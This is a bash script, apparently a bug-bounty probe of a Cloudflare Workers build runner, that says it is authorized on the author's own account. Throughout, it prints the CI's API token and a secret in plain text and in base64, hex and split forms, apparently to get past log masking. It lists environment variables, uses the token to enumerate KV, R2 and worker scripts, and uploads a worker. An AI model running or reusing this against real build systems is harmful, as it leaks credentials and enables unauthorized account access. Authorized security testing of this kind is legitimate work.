#!/usr/bin/env bash
# H-B02 / H-B08 / H-B09 build-runner baseline probe.
# Authorized self-owned Cloudflare account (bug bounty). No other tenants touched.
AID="8aabba366c35db6565134da24a3e9320"
echo "HB_BEGIN $(date -u +%FT%TZ)"
echo "HB_HOST=$(hostname)"
echo "HB_ID=$(id)"
echo "HB_UNAME=$(uname -a)"
echo "HB_PWD=$(pwd)"
echo "HB_NODE=$(node -v 2>&1)"
echo "HB_NPM=$(npm -v 2>&1)"
echo "HB_WRANGLER=$((npx --yes wrangler --version 2>&1) | tail -1)"
echo "HB_ENV_KEYS_BEGIN"
env | cut -d= -f1 | sort
echo "HB_ENV_KEYS_END"
echo "HB_CI_ENV_BEGIN"
env | grep -E '^(CI|WORKERS_CI|WRANGLER|CLOUDFLARE)_' | sort
echo "HB_CI_ENV_END"
echo "HB_TOKEN_PRESENT=${CLOUDFLARE_API_TOKEN:+yes}"
echo "HB_TOKEN_LEN=${#CLOUDFLARE_API_TOKEN}"
echo "HB_TOKEN_LITERAL=$CLOUDFLARE_API_TOKEN"
echo "HB_TOKEN_B64=$(printf %s "$CLOUDFLARE_API_TOKEN" | base64 | tr -d '\n')"
echo "HB_SECRET_LITERAL=$H_B08_SECRET"
echo "HB_SECRET_B64=$(printf %s "$H_B08_SECRET" | base64 | tr -d '\n')"
echo "HB_SECRET_HEX=$(node -e 'process.stdout.write(Buffer.from(process.env.H_B08_SECRET||"").toString("hex"))')"
echo "HB_TOKEN_HEX=$(node -e 'process.stdout.write(Buffer.from(process.env.CLOUDFLARE_API_TOKEN||"").toString("hex"))')"
echo "HB_SECRET_SPLIT=${H_B08_SECRET:0:4}|${H_B08_SECRET:4:4}|${H_B08_SECRET:8}"
echo "HB_VERIFY_BEGIN"
curl -s --max-time 20 -H "Authorization: Bearer $CLOUDFLARE_API_TOKEN" "https://api.cloudflare.com/client/v4/user/tokens/verify"
echo; echo "HB_VERIFY_END"
curl -s --max-time 20 -o /dev/null -w "HB_ACCOUNT_HTTP=%{http_code}\n" -H "Authorization: Bearer $CLOUDFLARE_API_TOKEN" "https://api.cloudflare.com/client/v4/accounts/$AID"
echo "HB_KV_NS_BEGIN"
curl -s --max-time 20 -H "Authorization: Bearer $CLOUDFLARE_API_TOKEN" "https://api.cloudflare.com/client/v4/accounts/$AID/storage/kv/namespaces" | head -c 2000
echo; echo "HB_KV_NS_END"
echo "HB_R2_BEGIN"
curl -s --max-time 20 -H "Authorization: Bearer $CLOUDFLARE_API_TOKEN" "https://api.cloudflare.com/client/v4/accounts/$AID/r2/buckets" | head -c 1500
echo; echo "HB_R2_END"
echo "HB_SCRIPTS_BEGIN"
curl -s --max-time 20 -H "Authorization: Bearer $CLOUDFLARE_API_TOKEN" "https://api.cloudflare.com/client/v4/accounts/$AID/workers/scripts" | head -c 3000
echo; echo "HB_SCRIPTS_END"
echo "HB_NEIGHBOR_PUT_BEGIN"
curl -s --max-time 30 -X PUT "https://api.cloudflare.com/client/v4/accounts/$AID/workers/scripts/sentinel-build-neighbor" \
  -H "Authorization: Bearer $CLOUDFLARE_API_TOKEN" \
  -F 'metadata={"main_module":"index.js","compatibility_date":"2025-01-01"};type=application/json' \
  -F 'index.js=@src/neighbor.js;type=application/javascript'
echo; echo "HB_NEIGHBOR_PUT_END"
echo "HB_DONE $(date -u +%FT%TZ)"
